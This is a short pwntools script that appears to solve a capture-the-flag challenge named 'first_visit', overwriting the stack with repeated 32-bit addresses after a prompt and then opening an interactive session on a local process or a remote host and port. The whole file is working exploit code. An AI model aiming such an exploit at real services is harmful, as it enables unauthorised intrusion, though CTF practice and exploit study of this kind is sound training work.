from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./first_visit"
exe = context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p32(_data, endian)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = (p(0x804a800) + p(0x8048577)) * 0x50
    _sendline(b'you have?\'', payload)
    check()

if __name__ == "__main__":
    main()
